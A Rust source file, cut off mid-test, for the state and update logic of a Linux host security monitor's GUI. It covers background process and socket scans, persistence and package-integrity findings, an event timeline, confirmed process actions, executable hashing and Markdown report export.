//! Security monitor state: periodic background scans, findings tracking, event timeline and
//! the filters of the Connections, Processes and Threats pages

use std::collections::{HashMap, HashSet, VecDeque};
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use iced::Task;

use crate::RunningPage;
use crate::gui::types::message::Message;
use crate::security::actions::{self, ProcAction};
use crate::security::findings::{Category, Finding, Severity, Verdict};
use crate::security::integrity;
use crate::security::persistence::{DeepScanReport, ScanRoots, deep_scan};
use crate::security::procfs::{CLOCK_TICKS, ProcessInfo};
use crate::security::rules::{self, HOT_CPU_PERCENT};
use crate::security::snapshot::SystemSnapshot;
use crate::security::sockets::{AddrScope, Direction, Proto};

/// Seconds between two process / socket scans
pub const SCAN_INTERVAL_SECS: u64 = 2;
/// Maximum number of security events kept in the timeline
const MAX_EVENTS: usize = 500;
/// Maximum number of process starts kept (a separate log, so a busy machine starting many
/// short-lived processes cannot push security events out of the timeline)
const MAX_PROCESS_EVENTS: usize = 500;

#[derive(Debug, Clone)]
pub enum SecurityMessage {
    /// Periodic trigger of a process / socket scan
    Tick,
    Scanned(Arc<SystemSnapshot>),
    ScanFailed,
    /// Starts a deep (persistence and integrity) scan
    DeepScan,
    DeepScanned(Arc<DeepScanReport>),
    ConnSearch(String),
    ConnDirection(Option<Direction>),
    ConnProto(Option<Proto>),
    ConnScope(Option<AddrScope>),
    ConnSuspicious(bool),
    ConnHideLoopback(bool),
    ConnSort(ConnSort),
    ProcSearch(String),
    ProcView(ProcView),
    ProcShow(ProcShow),
    ProcSort(ProcSort),
    ProcHideKernel(bool),
    /// Selects a process in the Processes page
    SelectProcess(Option<u32>),
    /// Selects a process and opens the Processes page
    InspectProcess(u32),
    ThreatMinSeverity(Severity),
    ThreatCategory(Option<Category>),
    ThreatSearch(String),
    Dismiss(String),
    RestoreDismissed,
    Copy(String),
    /// Shows packet-capture / raw sockets instead of TCP / UDP connections
    ConnShowLink(bool),
    /// Asks to apply an action to a process: a confirmation is shown first
    RequestAction(u32, ProcAction),
    /// Confirms (true) or cancels (false) the pending process action
    ConfirmAction(bool),
    /// Computes the SHA-256 of a process's executable
    HashExe(u32),
    Hashed(u32, u64, Option<String>),
    /// Opens a web page in the default browser
    OpenUrl(String),
    /// Saves a Markdown report of the current findings
    ExportReport,
    Exported(Result<String, String>),
    /// Turns sound and desktop alerts for new high / critical indicators on or off
    ToggleAlerts(bool),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ConnSort {
    #[default]
    Process,
    Remote,
    LocalPort,
    State,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ProcView {
    #[default]
    Tree,
    List,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ProcShow {
    #[default]
    All,
    WithNetwork,
    Flagged,
    Root,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ProcSort {
    #[default]
    Pid,
    Cpu,
    Memory,
    Name,
    Connections,
}

#[derive(Debug, Clone, Default)]
pub struct ConnFilter {
    pub search: String,
    pub direction: Option<Direction>,
    pub proto: Option<Proto>,
    pub scope: Option<AddrScope>,
    pub suspicious_only: bool,
    pub hide_loopback: bool,
    pub sort: ConnSort,
    /// Show packet-capture and raw IP sockets
    pub link_sockets: bool,
}

#[derive(Debug, Clone)]
pub struct ProcFilter {
    pub search: String,
    pub view: ProcView,
    pub show: ProcShow,
    pub sort: ProcSort,
    pub hide_kernel: bool,
}

impl Default for ProcFilter {
    fn default() -> Self {
        Self {
            search: String::new(),
            view: ProcView::Tree,
            show: ProcShow::All,
            sort: ProcSort::Pid,
            hide_kernel: true,
        }
    }
}

#[derive(Debug, Clone)]
pub struct ThreatFilter {
    pub min_severity: Severity,
    pub category: Option<Category>,
    pub search: String,
}

impl Default for ThreatFilter {
    fn default() -> Self {
        Self {
            min_severity: Severity::Low,
            category: None,
            search: String::new(),
        }
    }
}

/// One entry of the security timeline
#[derive(Debug, Clone, PartialEq)]
pub struct SecurityEvent {
    /// Increasing sequence number, orders events across the two logs
    pub seq: u64,
    pub time: String,
    pub severity: Severity,
    pub text: String,
    pub pid: Option<u32>,
}

#[derive(Debug, Default)]
pub struct SecurityMonitor {
    pub snapshot: Option<Arc<SystemSnapshot>>,
    /// CPU usage per pid, in percent of one core, over the last scan interval
    pub cpu: HashMap<u32, f32>,
    hot_scans: HashMap<u32, u32>,
    pub live_findings: Vec<Finding>,
    pub deep: Option<Arc<DeepScanReport>>,
    pub scan_running: bool,
    pub deep_running: bool,
    /// Security events (indicators raised and cleared, listening ports), newest first
    pub events: VecDeque<SecurityEvent>,
    /// Process starts, newest first
    pub process_events: VecDeque<SecurityEvent>,
    event_seq: u64,
    /// Active live indicators: id -> title, to describe them once they clear
    known_live: HashMap<String, String>,
    known_deep: HashSet<String>,
    known_listeners: Option<HashMap<String, Option<u32>>>,
    pub dismissed: HashSet<String>,
    pub conn_filter: ConnFilter,
    pub proc_filter: ProcFilter,
    pub threat_filter: ThreatFilter,
    pub selected_pid: Option<u32>,
    /// Start time of the selected process, so a pid reused by another process is not shown
    /// in its place
    selected_start: Option<u64>,
    /// Process action waiting for confirmation: pid, start time, action
    pub pending_action: Option<(u32, u64, ProcAction)>,
    /// Outcome of the last process action, and whether it failed
    pub action_status: Option<(String, bool)>,
    /// SHA-256 of executables by (pid, start time); `None` when it could not be read
    pub exe_hashes: HashMap<(u32, u64), Option<String>>,
    pub hashing: HashSet<(u32, u64)>,
    /// Outcome of the last report export
    pub export_status: Option<(String, bool)>,
    /// New high / critical indicators to announce (sound and desktop notification)
    pub alerts: Vec<Finding>,
    pub alerts_enabled: bool,
}

/// Runs `f` on its own thread so a scan never blocks the GUI
pub(crate) async fn blocking<T: Send + 'static>(
    f: impl FnOnce() -> T + Send + 'static,
) -> Option<T> {
    let (tx, rx) = async_channel::bounded(1);
    std::thread::spawn(move || {
        let _ = tx.send_blocking(f());
    });
    rx.recv().await.ok()
}

/// Opens a web page with the desktop's default browser
fn open_url(url: &str) {
    #[cfg(target_os = "linux")]
    let opener = "xdg-open";
    #[cfg(target_os = "macos")]
    let opener = "open";
    #[cfg(windows)]
    let opener = "explorer";
    let _ = std::process::Command::new(opener)
        .arg(url)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn();
}

/// Asks where to save the report and writes it; `Err("")` when the dialog was cancelled
async fn save_report(report: String) -> Result<String, String> {
    let name = format!(
        "vensniffer-security-report-{}.md",
        jiff::Zoned::now().strftime("%Y%m%d-%H%M%S")
    );
    let file = rfd::AsyncFileDialog::new()
        .set_title("Save security report")
        .set_directory(std::env::var("HOME").unwrap_or_default())
        .set_file_name(name)
        .add_filter("Markdown", &["md"])
        .save_file()
        .await
        .ok_or_else(String::new)?;
    let path = file.path().to_path_buf();
    tokio::fs::write(&path, report)
        .await
        .map_err(|e| format!("{}: {e}", path.display()))?;
    Ok(path.display().to_string())
}

/// Shows a desktop notification (freedesktop `notify-send`) for a new serious indicator
pub fn desktop_alert(f: &Finding) {
    #[cfg(target_os = "linux")]
    {
        let _ = std::process::Command::new("notify-send")
            .args([
                "--app-name=VenSniffer",
                "--urgency=critical",
                "--icon=security-high",
                &format!("VenSniffer: {} indicator", f.severity),
                &format!(
                    "{}\n{}",
                    f.title,
                    f.detail.chars().take(240).collect::<String>()
                ),
            ])
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();
    }
    #[cfg(not(target_os = "linux"))]
    let _ = f;
}

fn now_hms() -> String {
    jiff::Zoned::now().strftime("%H:%M:%S").to_string()
}

impl SecurityMonitor {
    /// A monitor that already knows which indicators the user dismissed
    pub fn with_dismissed(dismissed: &[String], alerts_enabled: bool) -> Self {
        Self {
            dismissed: dismissed.iter().cloned().collect(),
            alerts_enabled,
            ..Self::default()
        }
    }

    pub fn update(&mut self, msg: SecurityMessage) -> Task<Message> {
        match msg {
            SecurityMessage::Tick => {
                let mut tasks = Vec::new();
                if !self.scan_running {
                    self.scan_running = true;
                    tasks.push(Task::perform(
                        blocking(|| {
                            SystemSnapshot::scan(Path::new("/proc"), Path::new("/etc/passwd"))
                        }),
                        |res| {
                            Message::Security(res.map_or(SecurityMessage::ScanFailed, |s| {
                                SecurityMessage::Scanned(Arc::new(s))
                            }))
                        },
                    ));
                }
                if self.deep.is_none() && !self.deep_running {
                    tasks.push(self.start_deep_scan());
                }
                return Task::batch(tasks);
            }
            SecurityMessage::Scanned(snap) => {
                self.scan_running = false;
                self.apply_scan(snap);
            }
            SecurityMessage::ScanFailed => self.scan_running = false,
            SecurityMessage::DeepScan => {
                if !self.deep_running {
                    return self.start_deep_scan();
                }
            }
            SecurityMessage::DeepScanned(report) => {
                self.deep_running = false;
                self.apply_deep(report);
            }
            SecurityMessage::ConnSearch(s) => self.conn_filter.search = s,
            SecurityMessage::ConnDirection(d) => self.conn_filter.direction = d,
            SecurityMessage::ConnProto(p) => {
                self.conn_filter.proto = p;
                self.conn_filter.link_sockets = false;
            }
            SecurityMessage::ConnScope(s) => self.conn_filter.scope = s,
            SecurityMessage::ConnSuspicious(b) => self.conn_filter.suspicious_only = b,
            SecurityMessage::ConnHideLoopback(b) => self.conn_filter.hide_loopback = b,
            SecurityMessage::ConnSort(s) => self.conn_filter.sort = s,
            SecurityMessage::ProcSearch(s) => self.proc_filter.search = s,
            SecurityMessage::ProcView(v) => self.proc_filter.view = v,
            SecurityMessage::ProcShow(s) => self.proc_filter.show = s,
            SecurityMessage::ProcSort(s) => self.proc_filter.sort = s,
            SecurityMessage::ProcHideKernel(b) => self.proc_filter.hide_kernel = b,
            SecurityMessage::SelectProcess(pid) => self.select(pid),
            SecurityMessage::InspectProcess(pid) => {
                self.select(Some(pid));
                return Task::done(Message::ChangeRunningPage(RunningPage::Processes));
            }
            SecurityMessage::ThreatMinSeverity(s) => self.threat_filter.min_severity = s,
            SecurityMessage::ThreatCategory(c) => self.threat_filter.category = c,
            SecurityMessage::ThreatSearch(s) => self.threat_filter.search = s,
            SecurityMessage::Dismiss(id) => {
                self.dismissed.insert(id);
            }
            SecurityMessage::RestoreDismissed => self.dismissed.clear(),
            SecurityMessage::Copy(text) => return iced::clipboard::write(text),
            SecurityMessage::ConnShowLink(b) => self.conn_filter.link_sockets = b,
            msg @ (SecurityMessage::RequestAction(..)
            | SecurityMessage::ConfirmAction(_)
            | SecurityMessage::HashExe(_)
            | SecurityMessage::Hashed(..)
            | SecurityMessage::OpenUrl(_)
            | SecurityMessage::ExportReport
            | SecurityMessage::Exported(_)) => return self.tool_message(msg),
            SecurityMessage::ToggleAlerts(b) => self.alerts_enabled = b,
        }
        Task::none()
    }

    /// Process actions, hashing, links and report export
    fn tool_message(&mut self, msg: SecurityMessage) -> Task<Message> {
        match msg {
            SecurityMessage::RequestAction(pid, action) => {
                self.action_status = None;
                self.pending_action = self
                    .snapshot
                    .as_ref()
                    .and_then(|s| s.processes.get(&pid))
                    .map(|p| (pid, p.start_ticks, action));
            }
            SecurityMessage::ConfirmAction(confirmed) => {
                if let Some((pid, start, action)) = self.pending_action.take()
                    && confirmed
                {
                    let kernel_thread = self
                        .snapshot
                        .as_ref()
                        .and_then(|s| s.processes.get(&pid))
                        .is_some_and(|p| p.kernel_thread);
                    let res = actions::apply(Path::new("/proc"), pid, start, kernel_thread, action);
                    self.push_event(
                        Severity::Info,
                        match &res {
                            Ok(m) => format!("Action: {m}"),
                            Err(e) => format!("Action failed: {e}"),
                        },
                        Some(pid),
                    );
                    self.action_status = Some(match res {
                        Ok(m) => (m, false),
                        Err(e) => (e, true),
                    });
                }
            }
            SecurityMessage::HashExe(pid) => {
                let Some(start) = self
                    .snapshot
                    .as_ref()
                    .and_then(|s| s.processes.get(&pid))
                    .map(|p| p.start_ticks)
                else {
                    return Task::none();
                };
                if self.hashing.insert((pid, start)) {
                    // /proc/<pid>/exe is the file the process really runs, even if the path
                    // on disk was replaced or deleted
                    return Task::perform(
                        blocking(move || {
                            integrity::sha256_file(
                                &Path::new("/proc").join(pid.to_string()).join("exe"),
                            )
                        }),
                        move |res| {
                            Message::Security(SecurityMessage::Hashed(pid, start, res.flatten()))
                        },
                    );
                }
            }
            SecurityMessage::Hashed(pid, start, hash) => {
                self.hashing.remove(&(pid, start));
                self.exe_hashes.insert((pid, start), hash);
            }
            SecurityMessage::OpenUrl(url) => open_url(&url),
            SecurityMessage::ExportReport => {
                let report = self.report_markdown();
                return Task::perform(save_report(report), |res| {
                    Message::Security(SecurityMessage::Exported(res))
                });
            }
            SecurityMessage::Exported(res) => {
                self.export_status = Some(match res {
                    Ok(path) => (format!("Report saved to {path}"), false),
                    Err(e) if e.is_empty() => return Task::none(),
                    Err(e) => (format!("Report not saved: {e}"), true),
                });
            }
            _ => {}
        }
        Task::none()
    }

    /// SHA-256 of the selected process's executable: `None` if not computed yet, `Some(None)`
    /// if it could not be read
    pub fn selected_hash(&self) -> Option<&Option<String>> {
        let p = self.selected_process()?;
        self.exe_hashes.get(&(p.pid, p.start_ticks))
    }

    /// A Markdown report of the current state: verdict, indicators, integrity, SSH activity,
    /// sessions, network exposure, autostart inventory and the recent timeline
    #[allow(clippy::too_many_lines)]
    pub fn report_markdown(&self) -> String {
        use std::fmt::Write;
        let cell = |s: &str| s.replace('|', "\\|").replace('\n', " ");
        let host = std::fs::read_to_string("/proc/sys/kernel/hostname").unwrap_or_default();
        let mut md = String::new();
        let _ = writeln!(md, "# VenSniffer security report\n");
        let _ = writeln!(
            md,
            "Host **{}** · generated {} · verdict **{}**\n",
            host.trim(),
            jiff::Zoned::now().strftime("%Y-%m-%d %H:%M:%S %Z"),
            self.verdict().headline()
        );
        let active = self.active_findings();
        let _ = writeln!(md, "## Indicators ({})\n", active.len());
        if active.is_empty() {
            let _ = writeln!(md, "No active indicators.\n");
        } else {
            let _ = writeln!(md, "| Severity | Indicator | Details | MITRE ATT&CK |");
            let _ = writeln!(md, "|---|---|---|---|");
            for f in &active {
                let _ = writeln!(
                    md,
                    "| {} | {} | {} | {} |",
                    f.severity,
                    cell(&f.title),
                    cell(&f.detail),
                    f.mitre
                );
            }
            md.push('\n');
        }
        let hidden = self.dismissed_active_count();
        if hidden > 0 {
            let _ = writeln!(
                md,
                "{hidden} more indicator(s) were reviewed and dismissed.\n"
            );
        }
        if let Some(deep) = &self.deep {
            let i = &deep.integrity;
            let _ = writeln!(md, "## Package integrity\n");
            if i.package_db {
                let _ = writeln!(
                    md,
                    "{} running system program(s) match their package checksums, {} differ, {} belong to no package.\n",
                    i.verified,
                    i.modified.len(),
                    i.unowned.len()
                );
                for (path, pkg) in &i.modified {
                    let _ = writeln!(md, "- MODIFIED `{path}` (package {pkg})");
                }
                for path in &i.unowned {
                    let _ = writeln!(md, "- not from a package: `{path}`");
                }
                md.push('\n');
            } else {
                let _ = writeln!(md, "No dpkg package database on this system.\n");
            }
            let _ = writeln!(md, "## SSH activity\n");
            if deep.auth_logs.is_empty() {
                let _ = writeln!(md, "No readable authentication log.\n");
            } else {
                let _ = writeln!(
                    md,
                    "From {}: {} failed attempt(s) from {} address(es), {} successful login(s).\n",
                    deep.auth_logs.join(", "),
                    deep.ssh_failed_attempts,
                    deep.ssh_failed_sources,
                    deep.ssh_logins.len()
                );
                for l in deep.ssh_logins.iter().take(20) {
                    let _ = writeln!(md, "- {} {} from {} ({})", l.time, l.user, l.from, l.method);
                }
                md.push('\n');
            }
            let _ = writeln!(
                md,
                "## Autostart and persistence inventory ({})\n",
                deep.inventory.len()
            );
            let _ = writeln!(md, "| Kind | Location | Entry | Modified |");
            let _ = writeln!(md, "|---|---|---|---|");
            for item in &deep.inventory {
                let _ = writeln!(
                    md,
                    "| {} | {} | {} | {} |",
                    item.kind,
                    cell(&item.location),
                    cell(&item.entry),
                    item.modified_days
                        .map_or_else(|| "?".to_string(), |d| format!("{d} day(s) ago"))
                );
            }
            md.push('\n');
        }
        if let Some(snap) = &self.snapshot {
            let _ = writeln!(md, "## Logged-in sessions ({})\n", snap.sessions.len());
            for s in &snap.sessions {
                let _ = writeln!(
                    md,
                    "- {} on {}{}",
                    s.user,
                    s.line,
                    if s.is_remote() {
                        format!(
                            " from {}",
                            s.addr.map_or_else(|| s.host.clone(), |a| a.to_string())
                        )
                    } else {
                        String::new()
                    }
                );
            }
            md.push('\n');
            let mut listening: Vec<String> = snap
                .sockets
                .iter()
                .filter(|s| {
                    s.direction == Direction::Listening && s.remote_scope() != AddrScope::Loopback
                })
                .map(|s| {
                    format!(
                        "| {} | {} | {} |",
                        s.proto.label(),
                        s.local,
                        cell(&snap.owner(s).map_or_else(
                            || "?".to_string(),
                            |p| format!("{} ({})", p.name, p.pid)
                        ))
                    )
                })
                .collect();
            listening.sort();
            listening.dedup();
            let _ = writeln!(
                md,
                "## Ports reachable from the network ({})\n",
                listening.len()
            );
            if !listening.is_empty() {
                let _ = writeln!(md, "| Proto | Address | Process |\n|---|---|---|");
                let _ = writeln!(md, "{}\n", listening.join("\n"));
            }
            let mut public: Vec<String> = snap
                .sockets
                .iter()
                .filter(|s| {
                    s.direction != Direction::Listening && s.remote_scope() == AddrScope::Public
                })
                .map(|s| {
                    format!(
                        "| {} | {} | {} | {} |",
                        s.direction.label(),
                        s.proto.label(),
                        s.remote,
                        cell(&snap.owner(s).map_or_else(
                            || "?".to_string(),
                            |p| format!("{} ({})", p.name, p.pid)
                        ))
                    )
                })
                .collect();
            public.sort();
            public.dedup();
            let _ = writeln!(
                md,
                "## Connections with the public internet ({})\n",
                public.len()
            );
            if !public.is_empty() {
                let _ = writeln!(
                    md,
                    "| Direction | Proto | Remote | Process |\n|---|---|---|---|"
                );
                let _ = writeln!(md, "{}\n", public.join("\n"));
            }
            let _ = writeln!(
                md,
                "## Packet-capture and raw sockets ({})\n",
                snap.link_sockets.len()
            );
            for ls in &snap.link_sockets {
                let _ = writeln!(
                    md,
                    "- {:?} socket, {} - {}",
                    ls.kind,
                    ls.protocol_label(),
                    snap.link_owner(ls).map_or_else(
                        || "owner unknown".to_string(),
                        |p| format!("{} ({})", p.name, p.pid)
                    )
                );
            }
            md.push('\n');
        }
        let _ = writeln!(md, "## Timeline (most recent first)\n");
        for e in self.timeline(Severity::Low).into_iter().take(100) {
            let _ = writeln!(md, "- {} [{}] {}", e.time, e.severity, e.text);
        }
        md
    }

    fn select(&mut self, pid: Option<u32>) {
        self.selected_pid = pid;
        self.selected_start = pid.and_then(|pid| {
            self.snapshot
                .as_ref()?
                .processes
                .get(&pid)
                .map(|p| p.start_ticks)
        });
    }

    /// The selected process, if it is still running (and its pid was not reused since)
    pub fn selected_process(&self) -> Option<&ProcessInfo> {
        let p = self.snapshot.as_ref()?.processes.get(&self.selected_pid?)?;
        self.selected_start
            .is_none_or(|start| start == p.start_ticks)
            .then_some(p)
    }

    fn start_deep_scan(&mut self) -> Task<Message> {
        self.deep_running = true;
        Task::perform(blocking(|| deep_scan(&ScanRoots::default())), |res| {
            Message::Security(SecurityMessage::DeepScanned(Arc::new(
                res.unwrap_or_default(),
            )))
        })
    }

    fn new_event(&mut self, severity: Severity, text: String, pid: Option<u32>) -> SecurityEvent {
        self.event_seq += 1;
        SecurityEvent {
            seq: self.event_seq,
            time: now_hms(),
            severity,
            text,
            pid,
        }
    }

    fn push_event(&mut self, severity: Severity, text: String, pid: Option<u32>) {
        let event = self.new_event(severity, text, pid);
        self.events.push_front(event);
        self.events.truncate(MAX_EVENTS);
    }

    fn push_process_event(&mut self, text: String, pid: u32) {
        let event = self.new_event(Severity::Info, text, Some(pid));
        self.process_events.push_front(event);
        self.process_events.truncate(MAX_PROCESS_EVENTS);
    }

    /// Timeline entries at or above `min` severity, newest first; process starts are
    /// included when `min` is [`Severity::Info`]
    pub fn timeline(&self, min: Severity) -> Vec<&SecurityEvent> {
        let mut out: Vec<&SecurityEvent> =
            self.events.iter().filter(|e| e.severity >= min).collect();
        if min == Severity::Info {
            out.extend(self.process_events.iter());
            out.sort_unstable_by_key(|e| std::cmp::Reverse(e.seq));
        }
        out
    }

    /// Integrates a new process / socket snapshot: CPU usage, findings and timeline
    #[allow(clippy::too_many_lines)]
    pub fn apply_scan(&mut self, snap: Arc<SystemSnapshot>) {
        let first = self.snapshot.is_none();
        if let Some(prev) = &self.snapshot {
            let dt = snap.uptime_secs - prev.uptime_secs;
            self.cpu.clear();
            if dt > 0.0 {
                for p in snap.processes.values() {
                    if let Some(old) = prev.processes.get(&p.pid)
                        && old.start_ticks == p.start_ticks
                    {
                        #[allow(clippy::cast_precision_loss, clippy::cast_possible_truncation)]
                        let pct =
                            (p.cpu_ticks.saturating_sub(old.cpu_ticks) as f64 / CLOCK_TICKS / dt
                                * 100.0) as f32;
                        self.cpu.insert(p.pid, pct);
                    }
                }
            }
            // process starts (skipping kernel threads); a pid reused since the last scan
            // belongs to a new process
            let mut started: Vec<_> = snap
                .processes
                .values()
                .filter(|p| {
                    !p.kernel_thread
                        && prev
                            .processes
                            .get(&p.pid)
                            .is_none_or(|old| old.start_ticks != p.start_ticks)
                })
                .map(|p| {
                    (
                        p.pid,
                        format!(
                            "Process started: {} (pid {}, user {}) - {}",
                            p.name,
                            p.pid,
                            p.user,
                            p.cmdline_str()
                        ),
                    )
                })
                .collect();
            started.sort_unstable_by_key(|(pid, _)| *pid);
            for (pid, text) in started {
                self.push_process_event(text, pid);
            }
        }
        for (pid, pct) in &self.cpu {
            if *pct >= HOT_CPU_PERCENT {
                *self.hot_scans.entry(*pid).or_insert(0) += 1;
            }
        }
        self.hot_scans
            .retain(|pid, _| self.cpu.get(pid).is_some_and(|c| *c >= HOT_CPU_PERCENT));

        let findings = rules::evaluate(&snap, &self.hot_scans);
        let current: HashMap<String, String> = findings
            .iter()
            .map(|f| (f.id.clone(), f.title.clone()))
            .collect();
        if first {
            let active: Vec<&Finding> = findings
                .iter()
                .filter(|f| !self.dismissed.contains(&f.id))
                .collect();
            if let Some(worst) = active.iter().map(|f| f.severity).max() {
                self.push_event(
                    worst,
                    format!("Initial scan: {} live indicator(s)", active.len()),
                    None,
                );
            }
        } else {
            let new: Vec<&Finding> = findings
                .iter()
                .filter(|f| !self.known_live.contains_key(&f.id) && !self.dismissed.contains(&f.id))
                .collect();
            if self.alerts_enabled {
                self.alerts.extend(
                    new.iter()
                        .filter(|f| f.severity >= Severity::High)
                        .map(|f| (*f).clone()),
                );
            }
            let raised: Vec<(Severity, String, Option<u32>)> = new
                .iter()
                .map(|f| (f.severity, f.summary(), f.pid))
                .collect();
            for (severity, text, pid) in raised {
                self.push_event(severity, text, pid);
            }
            let mut cleared: Vec<(String, String)> = self
                .known_live
                .iter()
                .filter(|(id, _)| !current.contains_key(*id) && !self.dismissed.contains(*id))
                .map(|(id, title)| (id.clone(), title.clone()))
                .collect();
            cleared.sort();
            for (id, title) in cleared {
                let subject = id
                    .split_once(":pid:")
                    .map_or_else(String::new, |(_, pid)| format!(" (pid {pid} exited)"));
                self.push_event(
                    Severity::Info,
                    format!("Indicator cleared: {title}{subject}"),
                    None,
                );
            }
        }
        self.known_live = current;
        self.live_findings = findings;

        // listening sockets timeline
        let listeners: HashMap<String, Option<u32>> = snap
            .sockets
            .iter()
            .filter(|s| s.direction == Direction::Listening)
            .map(|s| {
                (
                    format!("{} {}", s.proto.label(), s.local),
                    snap.owner(s).map(|p| p.pid),
                )
            })
            .collect();
        if let Some(known) = &self.known_listeners {
            let mut opened: Vec<(String, Option<u32>)> = listeners
                .iter()
                .filter(|(k, _)| !known.contains_key(*k))
                .map(|(k, v)| (k.clone(), *v))
                .collect();
            opened.sort();
            let mut closed: Vec<String> = known
                .keys()
                .filter(|k| !listeners.contains_key(*k))
                .cloned()
                .collect();
            closed.sort();
            for (k, pid) in opened {
                let who = pid.and_then(|pid| snap.processes.get(&pid)).map_or_else(
                    || "unknown process".to_string(),
                    |p| format!("{} (pid {})", p.name, p.pid),
                );
                self.push_event(
                    Severity::Low,
                    format!("New listening port {k} - {who}"),
                    pid,
                );
            }
            for k in closed {
                self.push_event(Severity::Info, format!("Listening port closed {k}"), None);
            }
        }
        self.known_listeners = Some(listeners);
        self.events.truncate(MAX_EVENTS);
        self.snapshot = Some(snap);
    }

    /// Integrates a deep scan report
    pub fn apply_deep(&mut self, report: Arc<DeepScanReport>) {
        let first = self.deep.is_none();
        let new: Vec<(Severity, String)> = report
            .findings
            .iter()
            .filter(|f| !self.known_deep.contains(&f.id) && !self.dismissed.contains(&f.id))
            .map(|f| (f.severity, f.summary()))
            .collect();
        if !first && self.alerts_enabled {
            self.alerts.extend(
                report
                    .findings
                    .iter()
                    .filter(|f| {
                        f.severity >= Severity::High
                            && !self.known_deep.contains(&f.id)
                            && !self.dismissed.contains(&f.id)
                    })
                    .cloned(),
            );
        }
        if first {
            // dismissed indicators neither count nor set the severity of the summary
            let active: Vec<&Finding> = report
                .findings
                .iter()
                .filter(|f| !self.dismissed.contains(&f.id))
                .collect();
            self.push_event(
                active.iter().map(|f| f.severity).max().unwrap_or(Severity::Info),
                format!(
                    "Deep scan finished in {:.1} s: {} indicator(s), {} autostart entries inventoried, {} running programs verified against their packages",
                    Duration::from_millis(u64::try_from(report.duration_ms).unwrap_or(u64::MAX)).as_secs_f64(),
                    active.len(),
                    report.inventory.len(),
                    report.integrity.verified
                ),
                None,
            );
        } else {
            for (severity, text) in new {
                self.push_event(severity, text, None);
            }
        }
        self.known_deep = report.findings.iter().map(|f| f.id.clone()).collect();
        self.deep = Some(report);
    }

    /// All active (not dismissed) findings, most severe first
    pub fn active_findings(&self) -> Vec<&Finding> {
        let mut all: Vec<&Finding> = self
            .live_findings
            .iter()
            .chain(self.deep.iter().flat_map(|d| d.findings.iter()))
            .filter(|f| !self.dismissed.contains(&f.id))
            .collect();
        all.sort_by(|a, b| b.severity.cmp(&a.severity).then_with(|| a.id.cmp(&b.id)));
        all
    }

    /// Number of current indicators hidden because the user dismissed them
    pub fn dismissed_active_count(&self) -> usize {
        self.live_findings
            .iter()
            .chain(self.deep.iter().flat_map(|d| d.findings.iter()))
            .filter(|f| self.dismissed.contains(&f.id))
            .count()
    }

    pub fn verdict(&self) -> Verdict {
        Verdict::from_findings(self.active_findings())
    }

    /// Active findings per severity, indexed like `Severity::ALL`
    pub fn severity_counts(&self) -> [usize; 5] {
        let mut counts = [0; 5];
        for f in self.active_findings() {
            if let Some(i) = Severity::ALL.iter().position(|s| *s == f.severity) {
                counts[i] += 1;
            }
        }
        counts
    }

    /// Listening ports reachable from the network and connections with public addresses,
    /// once the first scan has run
    pub fn exposure(&self) -> Option<(usize, usize)> {
        let snap = self.snapshot.as_ref()?;
        let listening: HashSet<(Proto, std::net::SocketAddr)> = snap
            .sockets
            .iter()
            .filter(|s| {
                s.direction == Direction::Listening && s.remote_scope() != AddrScope::Loopback
            })
            .map(|s| (s.proto, s.local))
            .collect();
        let public = snap
            .sockets
            .iter()
            .filter(|s| {
                s.direction != Direction::Listening && s.remote_scope() == AddrScope::Public
            })
            .count();
        Some((listening.len(), public))
    }

    /// Number of active high and critical findings (shown on the Threats tab)
    pub fn alarm_count(&self) -> usize {
        self.active_findings()
            .iter()
            .filter(|f| f.severity >= Severity::High)
            .count()
    }

    /// Pids referenced by an active finding
    pub fn flagged_pids(&self) -> HashMap<u32, Severity> {
        let mut map: HashMap<u32, Severity> = HashMap::new();
        let mut flag = |pid: u32, severity: Severity| {
            let e = map.entry(pid).or_insert(severity);
            *e = (*e).max(severity);
        };
        let mut preloads: HashMap<&str, Severity> = HashMap::new();
        for f in self.active_findings() {
            if let Some(pid) = f.pid {
                flag(pid, f.severity);
            }
            if f.id.starts_with("preload:") {
                preloads.insert(f.id.as_str(), f.severity);
            }
        }
        // a preload indicator names one process but covers every process with that library
        if let Some(snap) = &self.snapshot
            && !preloads.is_empty()
        {
            for p in snap.processes.values() {
                if let Some(sev) = p
                    .ld_preload
                    .as_deref()
                    .and_then(rules::preload_id)
                    .and_then(|id| preloads.get(id.as_str()))
                {
                    flag(p.pid, *sev);
                }
            }
        }
        map
    }
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::similar_names,
    clippy::too_many_lines,
    clippy::assert_is_empty
)]
mod tests {
    use super::*;
    use crate::security::procfs::ProcessInfo;
    use crate::security::sockets::{SockState, SocketEntry};

    fn snap(
        uptime: f64,
        procs: Vec<ProcessInfo>,
        sockets: Vec<SocketEntry>,
    ) -> Arc<SystemSnapshot> {
        let socket_owner = procs
            .iter()
            .flat_map(|p| p.socket_inodes.iter().map(move |i| (*i, p.pid)))
            .collect();
        Arc::new(SystemSnapshot {
            processes: procs.into_iter().map(|p| (p.pid, p)).collect(),
            sockets,
            socket_owner,
            uptime_secs: uptime,
            ..SystemSnapshot::default()
        })
    }

    fn p(pid: u32, name: &str, exe: &str, cpu_ticks: u64) -> ProcessInfo {
        ProcessInfo {
            pid,
            ppid: 1,
            name: name.to_string(),
            exe: Some(exe.to_string()),
            cmdline: vec![exe.to_string()],
            user: "u".to_string(),
            uid: 1000,
            euid: 1000,
            cpu_ticks,
            fds_readable: true,
            ..ProcessInfo::default()
        }
    }

    fn listener(port: u16, inode: u64) -> SocketEntry {
        SocketEntry {
            proto: Proto::Tcp,
            local: format!("0.0.0.0:{port}").parse().unwrap(),
            remote: "0.0.0.0:0".parse().unwrap(),
            state: SockState::Listen,
            uid: 1000,
            inode,
            direction: Direction::Listening,
        }
    }

    #[test]
    fn test_cpu_findings_and_timeline() {
        let mut m = SecurityMonitor::default();
        m.apply_scan(snap(100.0, vec![p(10, "busy", "/usr/bin/busy", 0)], vec![]));
        assert!(m.events.is_empty(), "clean first scan logs nothing");
        // 2 seconds later: 200 ticks = 100% of a core
